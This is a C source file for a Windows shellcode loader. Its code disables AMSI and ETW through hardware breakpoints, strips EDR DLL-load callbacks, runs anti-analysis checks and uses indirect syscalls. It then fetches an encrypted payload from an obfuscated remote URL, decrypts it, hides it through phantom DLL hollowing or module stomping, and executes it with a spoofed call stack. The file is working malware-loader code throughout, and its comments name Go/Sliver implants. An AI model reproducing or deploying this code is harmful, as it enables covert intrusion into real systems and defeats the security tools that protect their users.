// =============================================
// main.c - Shellcode Loader
//
// Evasion:  Patchless AMSI/ETW (VEH + HW breakpoints)
// Memory:   Phantom DLL Hollowing -> Module Stomp -> NtAllocateVirtualMemory
// Thread:   Thread pool callback (TpAllocWork/TpPostWork)
// Stack:    Call gadget injection + tail-call spoofing
// Syscalls: Indirect with randomized gadget pool
// Crypto:   Chaskey-CTR (replaces RC4/SystemFunction032)
// Compress: LZNT1 via ntdll (optional, per-build)
// =============================================

#include "Common.h"

// Instantiate encoded data (auto-generated in Payload.h)
static unsigned char EncodedUrl[]    = INIT_ENCODED_URL;
static unsigned char ProtectedKey[]  = INIT_PROTECTED_KEY;
static unsigned char ChaskeyNonce[]  = INIT_CHASKEY_NONCE;

// -----------------------------------------------
// Decode XOR-encoded URL string at runtime
// -----------------------------------------------
static VOID DecodeUrl(OUT PCHAR pOut, IN PBYTE pEncoded, IN DWORD dwLen, IN BYTE bKey) {
    for (DWORD i = 0; i < dwLen; i++)
        pOut[i] = (CHAR)(pEncoded[i] ^ bKey);
}

// -----------------------------------------------
// Entry Point
// -----------------------------------------------
int Main(VOID) {

    NTAPI_FUNC  NtApis  = { 0 };
    API_HASHING WinApis = { 0 };
    NTSTATUS    STATUS  = 0x00;

    // --- IAT Camouflage ---
    IatCamouflage();

    // --- Anti-Analysis (skipped in DEBUG builds) ---
#ifndef DEBUG
    if (!AntiAnalysis())
        return 0;
#endif

    // --- Initialize indirect syscall engine ---
    // Builds gadget pool (all syscall;ret in ntdll) + resolves 5 NT syscalls
    if (!InitializeNtSyscalls(&NtApis))
        return 0;

    // --- Initialize WinAPI function pointers (PEB hash walking) ---
    if (!InitializeWinApis(&WinApis))
        return 0;

    // --- Blind EDR DLL load monitoring ---
    // Removes all LdrRegisterDllNotification callbacks so EDR
    // can't see subsequent LoadLibrary calls (amsi, wininet, ktmw32)
    BlindDllNotifications(&WinApis);

    // --- Patchless AMSI/ETW bypass ---
    // VEH + hardware breakpoints on EtwEventWrite/AmsiScanBuffer
    // NtContinue sets DR0/DR1 without ETW-TI telemetry
    PatchlessAmsiEtw(&WinApis);

    // --- Key recovery ---
    PBYTE pRealKey = NULL;
    if (!BruteForceDecryption(HINT_BYTE, ProtectedKey, KEY_SIZE, &pRealKey))
        return 0;

    // --- Download encrypted payload ---
    PBYTE pPayload      = NULL;
    DWORD dwPayloadSize = 0;

    CHAR szUrl[512] = { 0 };
    DecodeUrl(szUrl, EncodedUrl, URL_LENGTH, URL_XOR_KEY);
    LOG("[*] Downloading payload...");
    if (!DownloadPayload(&WinApis, szUrl, &pPayload, &dwPayloadSize)) {
        MemSet(pRealKey, 0, KEY_SIZE);
        HeapFree(GetProcessHeap(), 0, pRealKey);
        return 0;
    }
    MemSet(szUrl, 0, sizeof(szUrl));
    MemSet(EncodedUrl, 0, sizeof(EncodedUrl));
    LOG("[+] Payload loaded");

    // --- Decrypt with Chaskey-CTR ---
    if (!ChaskeyCtrDecrypt(pPayload, dwPayloadSize, pRealKey, ChaskeyNonce)) {
        HeapFree(GetProcessHeap(), 0, pPayload);
        MemSet(pRealKey, 0, KEY_SIZE);
        HeapFree(GetProcessHeap(), 0, pRealKey);
        return 0;
    }
    LOG("[+] Payload decrypted");

    // Wipe key material immediately
    MemSet(pRealKey, 0, KEY_SIZE);
    HeapFree(GetProcessHeap(), 0, pRealKey);
    pRealKey = NULL;
    MemSet(ProtectedKey, 0, sizeof(ProtectedKey));
    MemSet(ChaskeyNonce, 0, sizeof(ChaskeyNonce));

    // --- Decompress (if payload was LZNT1-compressed) ---
    PBYTE pShellcode      = pPayload;
    DWORD dwShellcodeSize = dwPayloadSize;

#if USE_COMPRESSION
    PBYTE pDecompressed = NULL;
    if (!DecompressPayload(&WinApis, pPayload, dwPayloadSize, &pDecompressed, PAYLOAD_SIZE)) {
        LOG("[!] Decompression failed");
        HeapFree(GetProcessHeap(), 0, pPayload);
        return 0;
    }
    LOG("[+] Payload decompressed");

    // Free compressed buffer, use decompressed
    MemSet(pPayload, 0, dwPayloadSize);
    HeapFree(GetProcessHeap(), 0, pPayload);
    pShellcode      = pDecompressed;
    dwShellcodeSize = PAYLOAD_SIZE;
#endif

    // ============================================================
    // Stage 1: Shellcode Placement (3-tier fallback)
    //
    // 1. Phantom DLL Hollowing (NTFS Transactions)
    //    - Section backed by rolled-back transacted file
    //    - EDR can't verify memory against disk (FILE_OBJECT mismatch)
    //    - Requires write access to System32 DLL (elevated)
    //
    // 2. Module Stomping
    //    - LoadLibrary + overwrite .text section
    //    - Memory attributed to signed DLL
    //    - Detectable by EDR integrity checks (disk vs memory)
    //
    // 3. NtAllocateVirtualMemory (last resort)
    //    - Private memory (most suspicious)
    //    - Always works regardless of shellcode size
    //
    // Memory protection is controlled by SHELLCODE_EXEC_PROT:
    //   RWX_SHELLCODE defined:   PAGE_EXECUTE_READWRITE (Go/Sliver)
    //   RWX_SHELLCODE undefined: PAGE_EXECUTE_READ (W^X)
    // ============================================================

    PVOID pExec   = NULL;
    BOOL  bPlaced = FALSE;

    // Try phantom DLL hollowing first
    bPlaced = PhantomDllHollow(&WinApis, &NtApis, pShellcode, dwShellcodeSize, &pExec);
    if (bPlaced) {
        LOG("[+] Shellcode placed via phantom DLL hollowing");
    }

    // Fall back to module stomping
    if (!bPlaced) {
        bPlaced = ModuleStomp(&WinApis, pShellcode, dwShellcodeSize, &pExec);
        if (bPlaced) {
            LOG("[+] Shellcode placed via module stomping");
        }
    }

    // Last resort: direct allocation (RW -> copy -> RX/RWX)
    if (!bPlaced) {
        LOG("[*] Fallback to NtAllocateVirtualMemory");

        SIZE_T sRegion = (SIZE_T)dwShellcodeSize;
        SET_SYSCALL(NtApis.NtAllocateVirtualMemory);
        STATUS = RunSyscall(
            (ULONG_PTR)(HANDLE)-1, (ULONG_PTR)&pExec,
            (ULONG_PTR)0, (ULONG_PTR)&sRegion,
            (ULONG_PTR)(MEM_COMMIT | MEM_RESERVE), (ULONG_PTR)PAGE_READWRITE,
            0, 0, 0, 0, 0, 0
        );
        if (!NT_SUCCESS(STATUS)) {
            HeapFree(GetProcessHeap(), 0, pShellcode);
            return 0;
        }

        MemCopy(pExec, pShellcode, dwShellcodeSize);

        // Change from RW to executable (RX or RWX)
        ULONG   dwOldProt  = 0;
        SIZE_T  sProtSize  = (SIZE_T)dwShellcodeSize;
        PVOID   pProtAddr  = pExec;

        SET_SYSCALL(NtApis.NtProtectVirtualMemory);
        STATUS = RunSyscall(
            (ULONG_PTR)(HANDLE)-1, (ULONG_PTR)&pProtAddr,
            (ULONG_PTR)&sProtSize, (ULONG_PTR)SHELLCODE_EXEC_PROT,
            (ULONG_PTR)&dwOldProt,
            0, 0, 0, 0, 0, 0, 0
        );
        if (!NT_SUCCESS(STATUS)) {
            HeapFree(GetProcessHeap(), 0, pShellcode);
            return 0;
        }
    }

    // Wipe original payload from heap
    MemSet(pShellcode, 0, dwShellcodeSize);
    HeapFree(GetProcessHeap(), 0, pShellcode);

    // ============================================================
    // Cleanup: Remove evasion artifacts before shellcode runs
    //
    // - Remove VEH handler (no longer needed)
    // - Clear debug register target addresses
    // - Wipe decoded strings from stack/globals
    // ============================================================

    CleanupEvasion(&WinApis);
    LOG("[+] Evasion cleanup complete");

    // ============================================================
    // Stage 2: Execution
    //
    // RWX_SHELLCODE (Go runtime): NtCreateThreadEx with 64MB
    //   StackReserve. Go's scheduler and GC require substantial
    //   stack space during initialization — thread pool callbacks
    //   have insufficient reserve and cause runtime crashes.
    //
    // Standard shellcode: Thread pool callback with call gadget
    //   injection for clean call stack spoofing:
    //   shellcode -> gadget site (ntdll) -> TppWorkpExecute
    //   -> TppWorkerThread -> RtlUserThreadStart
    // ============================================================

    BYTE xNtdll[] = XSTR_NTDLL_DLL;
    DEOBF(xNtdll);
    PVOID pNtdll = (PVOID)WinApis.pGetModuleHandleA((LPCSTR)xNtdll);

#ifdef RWX_SHELLCODE
    // Go runtime: dedicated thread with 64MB stack reserve
    HANDLE hThread = NULL;
    SET_SYSCALL(NtApis.NtCreateThreadEx);
    STATUS = RunSyscall(
        (ULONG_PTR)&hThread,
        (ULONG_PTR)0x1FFFFF,            // THREAD_ALL_ACCESS
        (ULONG_PTR)NULL,                // ObjectAttributes
        (ULONG_PTR)(HANDLE)-1,          // current process
        (ULONG_PTR)pExec,              // StartRoutine
        (ULONG_PTR)NULL,                // Argument
        (ULONG_PTR)0,                   // CreateFlags (run immediately)
        (ULONG_PTR)0,                   // ZeroBits
        (ULONG_PTR)0x100000,            // StackCommit  (1MB)
        (ULONG_PTR)0x4000000,           // StackReserve (64MB) — Go runtime requirement
        (ULONG_PTR)NULL,                // AttributeList
        0
    );
    if (!NT_SUCCESS(STATUS))
        return 0;

    LOG("[*] Go payload: executing via NtCreateThreadEx (64MB stack)...");

    // Wait on the thread handle then keep alive
    LARGE_INTEGER li;
    li.QuadPart = -315360000000000LL;
    while (TRUE) {
        SET_SYSCALL(NtApis.NtDelayExecution);
        RunSyscall(
            (ULONG_PTR)FALSE, (ULONG_PTR)&li,
            0, 0, 0, 0, 0, 0, 0, 0, 0, 0
        );
    }

#else
    // Standard shellcode: thread pool callback with call stack spoofing
    PVOID pCallGadget = NULL;
    if (pNtdll)
        pCallGadget = FindCallGadget(pNtdll);

    SetSpoofTarget(pExec, pCallGadget);

    fnTpAllocWork  pTpAllocWork  = (fnTpAllocWork)FetchExportAddress(pNtdll, TpAllocWork_JOAAT);
    fnTpPostWork   pTpPostWork   = (fnTpPostWork)FetchExportAddress(pNtdll, TpPostWork_JOAAT);

    if (!pTpAllocWork || !pTpPostWork)
        return 0;

    PVOID pWork = NULL;
    STATUS = pTpAllocWork(&pWork, (PVOID)SpoofCallback, NULL, NULL);
    if (!NT_SUCCESS(STATUS) || !pWork)
        return 0;

    LOG("[*] Executing via thread pool callback (spoofed stack)...");
    pTpPostWork(pWork);

    LARGE_INTEGER li;
    li.QuadPart = -315360000000000LL;
    while (TRUE) {
        SET_SYSCALL(NtApis.NtDelayExecution);
        RunSyscall(
            (ULONG_PTR)FALSE, (ULONG_PTR)&li,
            0, 0, 0, 0, 0, 0, 0, 0, 0, 0
        );
    }
#endif

    return 0;
}
